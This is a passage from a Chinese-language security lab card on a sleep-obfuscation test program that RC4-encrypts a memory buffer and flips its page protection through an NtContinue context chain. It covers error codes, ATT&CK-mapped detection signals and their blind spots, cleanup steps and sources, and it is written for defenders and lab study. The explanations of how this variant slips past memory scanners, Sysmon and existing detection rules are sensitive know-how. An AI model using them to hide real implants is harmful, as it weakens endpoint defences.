| 排除区重叠或保护/摘要核验不符 | 载荷与 TEB 栈、链栈、`LabSession`、EXE 或系统 DLL 范围重叠；基线不是 RX；恢复后摘要/`oldProt` 不符 | 入链前只读检查拒绝执行；恢复后 `verifyCompletedChain` 比对 `oldProt1==0x20`、`oldProt2==0x04`、逐页 `0x20` 与 FNV-1a 摘要 | 入链前重叠/基线错误：`3 / E_VERIFY`（不改保护）；恢复后核验失败：`3 / E_VERIFY`（守卫已先完成清理） |
| `VirtualAlloc`/线程/事件/导出解析系统失败 | 非权限类的内存耗尽、`CreateEventW`/`CreateThread`/`ResumeThread` 失败或 `LoadLibraryExW` 失败 | 发生在链启动前或由 RAII 守卫捕获；工作线程未确认退出时 `cleanupSession` 拒绝释放载荷与句柄 | `2 / E_INTERNAL`；`ERROR_ACCESS_DENIED` 为 `4 / E_PERM` |
| 配置、JSON 与命令行参数错误 | 显式 `<CONFIG_FILE>` 不存在、越界 `<SLEEP_MS>`（`<50` 或 `>300000`）、`<RC4_KEY>` 非 16 个 `0x21–0x7E` 字节、`<LOG_LEVEL>` 非四档枚举、JSON BOM/重复键/语法错/超 1 MiB、JSON 字段类型写错 | `loadConfig` 在触碰任何内核对象前拒绝；错误消息只含字段名与系统错误码，不回显密钥内容 | 参数/路径/取值范围/显式配置缺失：`1 / E_ARG`；文件读取权限拒绝：`4 / E_PERM`；JSON 语法/编码类：`3 / E_JSON`；JSON 字段类型不符：`3 / E_VERIFY` |
| `<SLEEP_MS>` 接近下限时的采样边界（非失败） | `<SLEEP_MS>=50`（允许下限）或调度抖动使链在首个 50 ms 采样切片前已解密恢复 RX | 链本身正常完成，全部密码学与保护核验通过；仅主线程未看到 RW 加密窗口 | 退出码 `0 / E_OK`；`stdout` 中 `window_observed=0 window_max_entropy=n/a`，不输出 `window.observed` 事件。教学采集时应把 `<SLEEP_MS>` 调到 `1000–5000` 并配合外部 10–50 ms 页快照采样 |
| 超时救援中 `TerminateThread` 兜底 | 重武装 `-50 ms` 后工作线程仍未在宽限期内退出（如卡在内核不可中断等待或被调试器冻结） | `stopWorkerIfNeeded` 只对**本进程自建链线程**调用 `TerminateThread`，随后递增 `rescueCount` 并由 `forceRecover` 解密与恢复保护 | `2 / E_TIMEOUT`（`rescue.terminate` + `fatal`）；被强杀线程不保证执行过析构，句柄与内存由随后进程退出或清理逻辑回收 |

## 对应检测观测

主 ATT&CK 技术：**[T1027 Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)**（载荷在睡眠期以 RC4 密文形式驻留内存，运行期还原明文）。本卡睡眠混淆机制关联的 ATT&CK ID 同时回填 **[T1106 Native API](https://attack.mitre.org/techniques/T1106/)**（直接调用 `ntdll!NtContinue` 原生 API 恢复上下文）与 **[T1620 Reflective Code Loading](https://attack.mitre.org/techniques/T1620/)**（ATT&CK 在 T1027 相关技术/睡眠混淆语境中常关联的运行期内存驻留加密与反射加载技术族；须注意**本卡本身不做反射 PE 加载、不解析导入表、不执行载荷**，仅加密惰性测试缓冲，T1620 是机制族关联而非本程序行为声称）。官方 ATT&CK 条目 URL 按技术编号给出，本次未联网复核其页面最新版本修订号。

库内判据与映射统一参照 [睡眠混淆与内存加密/检测映射](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md)（下称《检测映射》，判据 1–8 与第 1–6 节）、[机制与源码拆解](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/机制与源码拆解.md) 与专题 [README](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/README.md)。**本卡相对《检测映射》既有判据的关键变体差异**必须先讲清，否则直接照搬规则会漏检：

- 本卡 `SetWaitableTimer` 完成例程传 `NULL`，**不投递 APC**，工作线程阻塞在普通 `WaitForSingleObject(hTimer, INFINITE)`（非告警等待），而不是 `SleepEx`/`WaitForSingleObjectEx(..., TRUE)`/`NtDelayExecution` 的告警等待；因此《检测映射》判据 4 原文中“定时器 + `DelayExecution`/alertable 等待”的严格写法只能部分命中，需扩展为“匿名 `WaitableTimer` 创建/武装 + 同进程某工作线程阻塞在该计时器句柄的等待上（`UserRequest`/`WrUserRequest` 类等待原因，具体内核枚举值以目标 build 实测为准）”。
- 本卡 `NtContinue` 是**链工作线程从自己的代码路径直接调用**，**不调用 `NtQueueApcThread`**；因此《检测映射》判据 5（同一线程 APC 队列短时间被连续投递 6–10 次 `ApcRoutine=ntdll!NtContinue`）对本卡**不触发**。本卡对应的是判据 3（异常调用方栈帧）与判据 6（栈帧异常/不在正常模块栈上）的变体。
- 本卡载荷页是 `MEM_PRIVATE` 测试缓冲而非宿主映像 `.text`，但 `RX(0x20) → RW(0x04) → RX(0x20)` 翻转与加密期高熵在机制上与判据 1、2 完全同构。

按四类清单观测点逐项说明观测手段、字段与误报/盲区：

1. **高分辨率可等待计时器对象创建（匿名、`HIGH_RESOLUTION`、`TIMER_ALL_ACCESS`）**
   - 观测手段：ETW `Microsoft-Windows-Kernel-Timer`（事件 ID、字段与是否携带 flags 依 Windows build 而异，库内《检测映射》第 2 节已标注“依版本”，须在靶场用 `logman query -providers` / `netsh trace` 实测确认后再写解析规则）；或内核调试器/自研驱动/ETW-TI 类工具按对象类型枚举 `WaitableTimer` 句柄（`NtQuerySystemInformation(SystemExtendedHandleInformation)` 枚举同 PID 句柄表，再用 `NtQueryObject` 查对象类型名 `WaitableTimer` 与对象名称——本卡对象名为空）。普通用户态无法直接查询一个已创建计时器是否带 `HIGH_RESOLUTION` 标志，该标志主要在创建调用参数或内核计时器对象内部属性/定时器特征精度行为上间接体现。
   - 关联特征：同一 PID 在短时间内（本卡为毫秒级）新建匿名 `WaitableTimer` → 紧接着调用 `SetWaitableTimer`（`lPeriod=0`、负 `dueTime`）→ 同进程某工作线程随后阻塞等待该计时器句柄（`WaitForSingleObject` 内核路径）。若同时有 ETW-TI 或内核遥测捕获 `NtSetTimer`/`SetWaitableTimer` 调用栈，可检查调用方是否来自非预期模块或紧随内存保护切换。
   - 误报面：高分辨率可等待计时器在多媒體播放（音频/视频时钟同步）、浏览器媒体管线、游戏引擎帧率控制、PowerShell/.NET `Timer` 高精度封装及部分硬件监控软件中合法且常见，**单独一条“创建了高分辨率计时器”噪声很大**，必须与“随后 `RX↔RW` 翻转 + 同线程异常上下文切换/链栈等待”配对。
2. **`NtContinue` 从非映像栈（非 TIB 线程栈）恢复上下文**
   - 机制特征：链执行期间工作线程 `Rsp` 落在 64 KiB `MEM_PRIVATE`（`Type=0x20000`，非 `MEM_IMAGE`）链栈块内，且该地址区间不在当前线程 `TEB` 的 `StackBase`/`StackLimit`（`GetCurrentThreadStackLimits` 返回值）之内；每个 `ropCtx[i]` 的 `Rip` 虽指向 EXE `.text` 内的包装器（`MEM_IMAGE`），但 `Rsp` 指向的链栈槽位里存放的返回地址序列（下一个包装器地址或 `ChainJump` 返回点）呈异常密集排布，且 `Rip`/`Rsp` 切换不是经由普通 `call`/`ret` 栈展开完成。
   - 观测手段：ETW-TI（Threat Intelligence）或内核回调/测试驱动捕获 `NtProtectVirtualMemory`、`NtContinue` 调用栈与 `Rip`/`Rsp`（不同 EDR 对 `NtContinue` 的采集能力不一，微软 ETW-TI 公开文档并未把所有 EDR 的内部钩子点逐一枚举，字段存在性以目标环境实测为准）；在线内存取证或只读采样时对目标进程所有线程用 `GetThreadContext`（需先 `SuspendThread` 本卡线程或用内核接口，**不要在靶场外对业务线程强停**）检查 `Rsp` 是否落在 `[StackLimit, StackBase]` 之外，再用 `VirtualQuery` 查 `Rsp` 所在页 `Type == MEM_PRIVATE`；栈回溯工具（`StackWalk64`/`RtlVirtualUnwind`）跨链帧通常解出非标准模块边界或失败帧（对应《检测映射》判据 6 的“非标准栈”思想）。
   - 本卡相对典型 Ekko 链的差异（也是防守方观察时的去噪点）：本卡为了用 C++ 包装器检查 `VirtualProtect`/`SystemFunction032` 返回值，`ropCtx[i].Rip` 落在**本 EXE `.text` 的 `MEM_IMAGE` 包装函数入口**而非直接指向 `kernelbase!VirtualProtect`/`advapi32!SystemFunction032` 导出首址；但链栈页为 `MEM_PRIVATE` 且脱离 TEB 栈界这一点不变。若检测规则只写“`Rip` 指向 `MEM_PRIVATE` shellcode”，本卡这种 EXE 内包装器变体不会命中 `Rip` 那条子条件，却能命中“`Rsp` 在私有非线程栈块上”这条更本质的条件。
3. **载荷页保护周期翻转（`RX 0x20 → RW 0x04 → RX 0x20`）**
   - 观测手段：ETW-TI 的内存保护修改事件（对应 `NtProtectVirtualMemory`/`VirtualProtect`，常见字段含目标进程、基址、大小、旧/新保护值与调用栈，字段命名随采集提供程序版本不同）；自写轮询器或 pe-sieve 类工具按 `VirtualQuery` 间隔读取 `MEMORY_BASIC_INFORMATION.Protect` 与 `Type`。
   - 本卡可预期数值：起始 `0x20`（`PAGE_EXECUTE_READ`）→ 步 1 后 `0x04`（`PAGE_READWRITE`）并保持整个 `<SLEEP_MS>` 窗口（默认 2000 ms）→ 步 6 恢复 `0x20`。`oldProt1=0x20`、`oldProt2=0x04` 与 `Protect` 变化轨迹一一对应《检测映射》判据 1。
   - Sysmon 边界与误报：Sysmon **没有**内存保护属性变更事件（《检测映射》判据 7 及第 2 节明确列出），只开 Sysmon 看不到这条链。JIT（.NET CLR、V8、Java）、.NET 动态程序集生成、调试器下断点/恢复执行、安全软件自身的代码解包同样会改 `RX`/`RW`；有效配对是“同一 `MEM_PRIVATE` 区域在秒级窗口内 `RX→RW` 保持→`RW→RX` 还原 + 同进程匿名可等待计时器武装与句柄等待 + 栈上下文异常”三条中至少命中两条（对应《检测映射》第 4 节“配对提级”原则，阈值需靶场实测后调整，不在本卡写成已验证 Sigma 规则）。
4. **加密期内存高熵与扫描时机差**
   - 机制数值：未加密文本图样（带 `MZ` 头）香农熵通常在约 4.5–6 bit/byte；经 `SystemFunction032`（RC4）加密后字节近似均匀分布，熵升至约 `7.8–7.99 bit/byte`（库内判据 2 给出的经验线为 `7.5+ bit/byte`；小块 4 KiB 数据采样方差略大）。恢复明文后熵与 FNV-1a 摘要回到原值，`MZ` 标记与可读文本图样重新出现。
   - 时机差（判据 2 的“矛盾”在本卡具体化）：本卡加密窗口内页保护是 **RW 而非 RX/RWX**，只筛选 `PAGE_EXECUTE_READ`/`PAGE_EXECUTE_READWRITE` 的内存扫描器（包括不少 pe-sieve 默认策略或精简 YARA 扫描配置）在窗口期会直接跳过该区域；等链尾解密并恢复 RX 后，扫描器再看到的就是明文——**单在扫描时刻做高熵+RX 判定会双向漏掉本卡**。有效办法是在窗口期用 `VirtualQuery` 历史比对或定时快照发现“曾经从 RX 变 RW 且高熵、随后变回 RX”的时间序列，而不是只看瞬时熵或瞬时 RX。
   - 密钥与元数据残留：`LabSession.keyBytes`（16 字节测试密钥）与两个 16 字节 `UString32`（`Length=MaximumLength=16`、指针指向密钥或载荷）在睡眠期位于未加密的 `LabSession` 内存中，`CONTEXT` 数组里还存有指向 `VirtualProtect`/`SystemFunction032`/`SetWaitableTimer`/`WaitForSingleObject`/`NtContinue` 调用链步骤的包装器地址与参数指针，具备进程内存取证条件的分析人员可在转储中按 `0x10` 长度描述符簇与上下文数组结构定位链参数（本卡日志刻意不打印地址与密钥，因此自产日志不是这条证据的来源）。

**Sysmon / Windows 事件日志 / AMSI / YARA 的精确边界**（配合库内 [Sysmon日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[Windows日志分析](../../../../检测响应/Windows日志分析/README.md)、[Sigma规则](../../../../检测响应/Sigma规则/README.md) 与 [YARA文件规则](../../../../检测响应/YARA文件规则/README.md)）：

- **Sysmon EID 1 / 安全日志 4688（进程创建）**：直接双击或命令行启动 `timer_ntcontinue_sleep.exe` 会产生 EID 1 与（开启审核后）4688。若用户用 `--rc4-key` 命令行传测试密钥，该测试字符串会进入 `CommandLine`（生产环境中这同样是把密钥暴露在命令行审计里的坏习惯，因此本卡推荐 `CSKF_RC4_KEY` 环境变量或 JSON 文件）；若把本卡逻辑移植进被注入宿主，则注入宿主本身那条 EID 1 与链无关。
- **Sysmon EID 7（ImageLoad）**：程序首次调用 `LoadLibraryExW(L"advapi32.dll", ...)` 时，若宿主此前尚未加载 `advapi32.dll`（本程序默认不链接它，因此正常运行几乎必然在链准备期新加载一次），会出现一条 `ImageLoaded` 指向 `advapi32.dll`、签名为 Microsoft 的 EID 7。这属于弱线索，正常大量软件也会延迟加载 `advapi32.dll`；若 `advapi32.dll` 早已在宿主中加载，则不会产生这条 EID 7。
- **Sysmon EID 8（CreateRemoteThread）/ EID 10（ProcessAccess）**：本卡全部操作均在同一进程内进行，工作线程由 `CreateThread` 创建，**不产生 EID 8，也不会因自己访问自己而产生 EID 10**；外部 ETW/扫描器若跨进程打开本进程读内存，产生的是“外部扫描器进程 → 本进程”的 EID 10，而非本卡自产的 EID 10。
- **Sysmon EID 3（NetworkConnect）/ 22（DnsQuery）**：本卡不联网、不解析域名，正常无 EID 3/22；这正体现睡眠混淆常用于“两次 C2 回连之间压低内存可见性”的间隔期特征（与网络侧证据的关联思路见 [C2流量与协议特征/检测映射](../../C2流量与协议特征/检测映射.md)）。
- **Windows 安全日志**：4688/4689 只覆盖本 EXE 直接运行时的启动与退出（4689 需单独开启进程终止审核），对进程内页翻转、`NtContinue` 与 RC4 加解密无任何字段可见。
- **AMSI**：AMSI 扫描脚本、宏与 .NET 程序集内容，对原生代码的 `VirtualProtect`、RC4 页加密与 `NtContinue` 上下文链**完全不可见**。
- **YARA / Sigma 落地边界**：文件级 YARA 可在自有测试样本上匹配 `SystemFunction032` 字符串、`NtContinue` 字符串、连续构造 7 份 `CONTEXT` 的常数模式等**实现指纹**，但改函数名哈希解析、换 RC4 实现或改包装器数量即可绕过（与《检测映射》第 4 节一致）；内存 YARA 对高熵密文本身不能靠固定字节签名命中，必须结合时间窗口扫描。Sigma 只适合做外围进程启动命令行（如非授权测试终端出现 `timer_ntcontinue_sleep.exe` 或 `--sleep-ms` 参数）与 EID 7 首次加载 `advapi32.dll` 的关联，**不能**写成“已可稳定检出页翻转/非 TEB 栈 `NtContinue`”的 Sigma 规则——这些必须依赖 ETW-TI 或自写采集器。本卡所有规则名、阈值与事件字段均**未在靶场实测**，上线前须按《检测映射》第 6 节流程在隔离环境回填“机制 → 事件 → 字段是否出现”核对表。ETW 基础结构可另参库内 [ETW架构与绕过](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/README.md)。

## 清理与回滚

1. **程序内正常清理顺序（`cleanupSession`，幂等且顺序固定）**
   - 前置条件：只有 `s.workerDone` 或已确认 `hWorker` 收到 `WAIT_OBJECT_0`（工作线程已退出）才允许释放链栈、载荷与关闭 `hTimer`；工作线程仍存活时 `cleanupSession` 拒绝释放内存，防止另一线程正在 `WaitForSingleObject` 或访问 `LabSession` 时发生悬垂访问（use-after-free）。
   - 依次执行：`CancelWaitableTimer(hTimer)` 取消尚未触发的内核排程（幂等，未武装时调用无害）并 `CloseHandle` 关闭 `hTimer` → `CloseHandle` 关闭辅助事件 `doneEvent` 与工作线程句柄 `hWorker`（均把句柄置空）→ `VirtualFree(MEM_RELEASE)` 释放载荷页与 64 KiB 链栈 → `SecureZeroMemory` 清零 `keyBytes` 并清空 `rc4Key` 字符串 → `FreeLibrary` 释放 `hAdvapi32` 模块引用并清空 `pfnSysFunc`（必须在链全部结束后才减模块引用，避免卸载 `advapi32` 后仍跳转其中的函数）；随后由 `runLab` 写 `chain.ok` 事件并打印 `stdout` 摘要。
2. **异常与超时回滚顺序（`RecoveryGuard` + `forceRecover` + `stopWorkerIfNeeded`）**
   - 栈上 `RecoveryGuard` 析构函数覆盖 `runLab` 内所有提前抛错与部分初始化出口，先调用 `stopWorkerIfNeeded`：若工作线程仍在运行，优先用 `SetWaitableTimer(hTimer, -50ms 相对到期, 0, NULL, NULL, FALSE)` **重新武装同一个计时器**去唤醒阻塞在 `WaitForSingleObject(hTimer, INFINITE)` 的工作线程，让它自然走 `StepDecrypt`/`StepProtRx` 并退出（记 `rescue.rearm`）；只有在重武装后的宽限期（代码内固定切片预算）结束仍未退出时，才对本卡**自己创建的链线程**调用 `TerminateThread`（记 `rescue.terminate`、`rescueCount++`）。
   - 随后 `forceRecover` 在工作线程已停手的前提下做幂等恢复：若 `encrypted != 0` 或页摘要仍不等于 `origHash`，在主线程正常栈上直接调 `SystemFunction032` 做同参 RC4 还原；无论 `protectChanged` 标志如何，只要页仍处于已提交私有状态，就检查并恢复 `baselineProtect`（`PAGE_EXECUTE_READ`）并调用 `FlushInstructionCache`。所有恢复动作合并写一条 `recovery.forced` 事件。
   - 若恢复后仍检测到页保护异常或载荷处于半密文态，程序以 `2` 或 `3` 非零退出；由于惰性载荷只是本进程私有缓冲且从不执行，非零退出本身即完成风险隔离。
3. **`CancelWaitableTimer` 的正确理解（易错点回扣）**
   - 它只把计时器从内核计时器队列摘除，**不会清除已经被置位的信号态**（同步计时器在后续第一次等待时仍会立即返回并消耗信号态；手动重置计时器则会持续保持信号态直到再次重设）。
   - 它**不会唤醒**已经阻塞在 `WaitForSingleObject` 里的线程；要放行本卡工作线程，必须重新 `SetWaitableTimer` 给一个立即到期的负相对时间（本卡救援用 `-50 ms`），或直接等待其自然到期。
4. **进程终止后的操作系统回收与硬崩溃残留**
   - 无论是正常 `return 0`、受控错误 `return 1..4`，还是 `NtContinue` 触发的硬崩溃（如 `0xC0000005` 访问冲突、`0xC0000409` 快速失败）导致进程退出，Windows 内核都会关闭该进程句柄表中全部句柄（销毁最后一个引用的匿名 `WaitableTimer` 对象），释放其全部虚拟地址空间（含加密状态的载荷页、私有链栈与 `CONTEXT` 数组），不存在跨进程持久残留文件或内核驱动状态。
   - 硬崩溃发生在“已加密未解密”瞬间时，内存中的密文会随进程地址空间销毁而不复存在；**不需要、也不应该**为了解密而重启原进程（重启后是全新进程）。若硬崩溃发生在被测宿主进程内或破坏了宿主状态，应直接重启靶机上的宿主/测试进程；若虚拟机内核或 ETW/Sysmon 驱动状态因反复强测异常，回滚测试前创建的虚拟机快照。
5. **靶场文件、环境变量与采集配置清理命令（仅在靶机临时目录执行）**

   编译运行与审计过程中可能产生的临时文件：`timer_ntcontinue_sleep.exe`、`timer_ntcontinue_sleep.obj`、编译器自动生成的 `timer_ntcontinue_sleep.pdb`（若使用 `/Zi` 等开关时）、按卡示例自建的 `cskf.json`、重定向得到的 `selftest.jsonl`/`run.jsonl`，以及临时开启的 ETW 会话或额外 Sysmon 规则。清理示例（PowerShell，先核对当前路径确为专用临时目录）：

```powershell
# 确认位于专用隔离靶场临时目录后再执行；只删除本卡产生的具名文件，不用通配符扫无关目录
Remove-Item -LiteralPath .\timer_ntcontinue_sleep.exe, .\timer_ntcontinue_sleep.obj, .\timer_ntcontinue_sleep.pdb, .\cskf.json, .\selftest.jsonl, .\run.jsonl -Force -ErrorAction SilentlyContinue

# 若运行前在当前会话设置过本卡环境变量，清除它们（仅当前 PowerShell 会话生效）
Remove-Item Env:CSKF_CONFIG, Env:CSKF_LOG_LEVEL, Env:CSKF_SLEEP_MS, Env:CSKF_RC4_KEY, Env:CSKF_TIMER_FLAGS -ErrorAction SilentlyContinue

# 若临时启动过自建 ETW 会话（示例会话名 cskf-timer-lab），停止并删除该会话
logman stop cskf-timer-lab -ets 2>$null
logman delete cskf-timer-lab -ets 2>$null
```

   若靶场临时修改过 Sysmon 配置或 Windows 事件日志审核策略（如临时打开 4688/4689 命令行记录），测完用原备份配置恢复（例如 `sysmon -c original-sysmon.xml` 恢复 Sysmon 配置，或 `auditpol /set /subcategory:"Process Creation" /success:disable /failure:disable` 还原靶场原先的进程创建审核策略——具体子类别名称以靶机语言与组策略基线为准）。不要把临时测试密钥或日志文件提交进 Git 仓库。
6. **回滚后复验方法**
   - 在资源管理器或 PowerShell 中确认上述具名文件已不存在：`Test-Path .\timer_ntcontinue_sleep.exe` 返回 `False`。
   - 在任务管理器或 PowerShell 中确认无残留进程：`Get-Process -Name timer_ntcontinue_sleep -ErrorAction SilentlyContinue` 无输出（正常程序每轮执行完即自行退出，存活时间约为 `<SLEEP_MS>` 加毫秒级准备开销）。
   - 若之前运行过自建句柄查看工具（如 `handle.exe` 或内核句柄枚举脚本），确认系统中已不存在由 `timer_ntcontinue_sleep.exe` 持有的 `WaitableTimer` 句柄；`logman query -ets` 确认自建会话 `cskf-timer-lab` 已停止。
   - 清理与复验只操作本卡自有临时文件与进程，不涉及删除唯一原件或系统文件；具体采集配置恢复步骤也遵循 [数据契约](../../../../../项目文档/数据契约.md) 与库内 [代码卡导航](../README.md) 的靶场卫生要求。

## 来源与许可

### 库内依据（相对链接，均已核对存在）

- 卡结构、写作与组装规范：[数据契约](../../../../../项目文档/数据契约.md)、[写作规范](../../../../../项目文档/写作规范.md)、[代码卡组装公共约定（R-C2X-D02）](../../../../../项目文档/代码卡组装/公共约定.md)、[控制通道代码卡 README](../README.md)、清单认领行 R-C2X-218 所在 [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)。本卡只新增本文件，未改动上述公共文件。
- 睡眠混淆专题机制与检测映射（核心依据）：[睡眠混淆与内存加密 README](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/README.md)、[机制与源码拆解.md](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/机制与源码拆解.md)（第 1.2 节 `NtContinue` 上下文恢复与栈帧、第 1.6 节页保护切换、第 2–3 节计时器与链式变体、第 5.1 节 Ekko 链与 `SystemFunction032` 参数顺序核对）、[检测映射.md](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md)（第 1–3 节观测层次/字段/判据 1–8、第 4 节 YARA/Sigma 方向、第 5 节盲区、第 6 节隔离验证流程）、[Cronos-CronosSleep逐段注释.md](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/拆解注释/Cronos-CronosSleep逐段注释.md)、[来源说明：睡眠混淆与内存加密](../../../../参考资料/来源说明/红队与对抗/睡眠混淆与内存加密.md)。
- 相关代码卡与观测入口：[Ekko计时器.md](../../../../检测响应/免杀与终端规避/代码卡/规避/sleep/Ekko计时器.md)（对照 APC 完成例程 + 计时器队列回调与本卡 `NULL` 完成例程 + 句柄等待的差异；本卡代码独立编写，未复制其段落）、[C2流量与协议特征/检测映射.md](../../C2流量与协议特征/检测映射.md)（主机行为与后续网络回连关联）、[Sysmon日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[Windows日志分析](../../../../检测响应/Windows日志分析/README.md)、[Sigma规则](../../../../检测响应/Sigma规则/README.md)、[YARA文件规则](../../../../检测响应/YARA文件规则/README.md)、[ETW架构与绕过](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/README.md)。

### 外部文档、官方 API 与上游出处

| 来源 | 版本 / 固定提交 / 取得信息 | 本卡核对内容 | 许可与使用方式 |
| --- | --- | --- | --- |
| Windows SDK `synchapi.h` / `winnt.h`（`CreateWaitableTimerExW`、`SetWaitableTimer`、`VirtualProtect`、`WaitForSingleObject`、`CONTEXT`、`LARGE_INTEGER`） | Windows SDK 10.0.22621；2026-12-23 对照本机/库内头文件声明与公开常量核对 | `CreateWaitableTimerExW` 四参顺序（`lpTimerAttributes, lpTimerName, dwFlags, dwDesiredAccess`）、`CREATE_WAITABLE_TIMER_HIGH_RESOLUTION = 0x2` 与 `CREATE_WAITABLE_TIMER_MANUAL_RESET = 0x1`、`TIMER_ALL_ACCESS = 0x1F0003`、`PAGE_READWRITE = 0x04`、`PAGE_EXECUTE_READ = 0x20`、x64 `CONTEXT` 结构 | 头文件常量/声明属系统 SDK 事实性接口；代码为本卡原创重写 |
| [CreateWaitableTimerExW 官方文档](https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-createwaitabletimerexw)（Microsoft Learn） | 2026-12-23 按官方 API URL 登记；库内未单独归档 `nf-synchapi-createwaitabletimerexw.md` 原页，语义同时对照下方已归档 `CreateWaitableTimerW`/`SetWaitableTimer` 原文与 SDK 头文件 | `dwFlags` 支持 `HIGH_RESOLUTION`（Windows 10 1803 build 17134+）、不支持时返回 `NULL` + `ERROR_INVALID_PARAMETER`、`lpTimerName=NULL` 创建匿名计时器、`dwDesiredAccess` 访问掩码含义 | 官方文档参考，未复制大段英文原文；CC BY 4.0（Microsoft Learn 文档许可） |
| [库内归档：SetWaitableTimer](https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-setwaitabletimer)（本地副本见 [nf-synchapi-setwaitabletimer.md](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/synchapi/nf-synchapi-setwaitabletimer.md)） | MicrosoftDocs/sdk-api commit `656e9656bfaef34dd29cd7ee9e1146aec17e924c`（游标记录日期 2026-10-09）；库内取得日期 2026-12-21，本卡核对 2026-12-23 | `lpDueTime` 负值=相对、正值=绝对 `FILETIME`、单位 100 ns（`1 ms = 10000`）、`lPeriod=0` 单次、`pfnCompletionRoutine=NULL` 时置对象信号态而不调用 APC、`fResume` 与 `ERROR_NOT_SUPPORTED` 粘性 LastError、Win8+ 相对到期不计低功耗休眠 | CC BY 4.0；引用参数事实与短句规则并注明出处 |
| [库内归档：CreateWaitableTimerW](https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-createwaitabletimerw)（本地副本见 [nf-synchapi-createwaitabletimerw.md](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/synchapi/nf-synchapi-createwaitabletimerw.md)）与 [VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)（[nf-memoryapi-virtualprotect.md](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/memoryapi/nf-memoryapi-virtualprotect.md)） | 同上（`656e9656bfaef34dd29cd7ee9e1146aec17e924c`）；库内取得 2026-12-21，本卡核对 2026-12-23 | 计时器对象生命周期（最后句柄关闭即销毁）、`TIMER_ALL_ACCESS`/`TIMER_MODIFY_STATE`/`SYNCHRONIZE`；`VirtualProtect` 页粒度生效、`lpflOldProtect` 返回旧保护、未提交页失败不改页、执行属性变更后需 `FlushInstructionCache` | CC BY 4.0；同上 |
| [库内归档：Waitable timer objects](https://learn.microsoft.com/en-us/windows/win32/sync/waitable-timer-objects)（[waitable-timer-objects.md](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-win32/desktop-src/Sync/waitable-timer-objects.md)）与 [Using a waitable timer with an APC](https://learn.microsoft.com/en-us/windows/win32/sync/using-a-waitable-timer-with-an-asynchronous-procedure-call)（[using-a-waitable-timer-with-an-asynchronous-procedure-call.md](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-win32/desktop-src/Sync/using-a-waitable-timer-with-an-asynchronous-procedure-call.md)） | MicrosoftDocs/win32 commit `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583`（游标记录日期 2026-11-11）；库内取得 2026-12-21，本卡核对 2026-12-23 | 同步计时器信号态被一次等待消耗、手动重置保持信号态；`CancelWaitableTimer` 不移除已信号态也不唤醒已阻塞线程；APC 完成例程与直接等句柄冲突的警告（本卡用 `NULL` 完成例程规避） | CC BY 4.0；同上 |
| [Cronos（Idov31/Cronos）](https://github.com/Idov31/Cronos) | 固定提交 `474954c90afee6fe7da191fd9a5dc677ef46ccf0`；库内归档 [上游原文/Cronos/](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/Cronos/)（[Cronos.h](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/Cronos/headers/Cronos.h)、[Cronos.c](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/Cronos/src/Cronos.c)），库内取得 2026-12-21 | 16 字节 `UString32`/`CRYPT_BUFFER` 布局、`SystemFunction032` 的 `advapi32.dll` 导出与 RC4 两次互逆用法、负相对 `LARGE_INTEGER` 到期时间构造 | **GPL-3.0**；本卡仅核对结构布局与参数事实，**未复制、未改写 Cronos 源码行**（未把 GPL 代码混入本卡 MIT 代码） |
| [Ekko（Cracked5pider/Ekko）](https://github.com/Cracked5pider/Ekko) | 提交 `91c28afef00b9832cbcdddcee0298d32448a993a`（2022-08-24）；未在库内复制源码文件，仅经库内《机制与源码拆解》第 5.1 节与 [来源说明](../../../../参考资料/来源说明/红队与对抗/睡眠混淆与内存加密.md) 间接核对；库内登记取得 2026-12-21 | `VirtualProtect`/`SystemFunction032`/计时器/解密/还原/`NtContinue` 六步睡眠状态机思想来源；`SystemFunction032` 注释写反但寄存器参数为 `(Data, Key)` 的核对结论；本卡改为高分辨率可等待计时器 + `NULL` APC 完成例程 + 私有链栈包装器检查版 | 上游仓库根**无 `LICENSE`**（许可未明确）；因此不复制其源码字节，本卡全部 C++ 代码独立编写 |
| `ntdll.dll!NtContinue`、`RtlCaptureContext` 与 `advapi32.dll!SystemFunction032` 原型与行为 | 未公开 Win32 SDK 文档页（NT 原生/未文档化导出）；本卡按公开逆向资料与库内专题第 5.1 节核对其 x64 调用约定：`NTSTATUS NTAPI NtContinue(PCONTEXT, BOOLEAN)`、`VOID NTAPI RtlCaptureContext(PCONTEXT)`、`LONG NTAPI SystemFunction032(UString32*, UString32*)` | `NtContinue` 恢复 `Rip/Rsp`/寄存器且 `TestAlert=FALSE` 不触发 APC 测试；`RtlCaptureContext` 返回时捕获调用点上下文；`UString32` 16 字节布局与参数顺序 | Windows 系统二进制导出接口的事实性声明；运行时 `GetProcAddress` 解析，未分发微软 DLL 字节 |
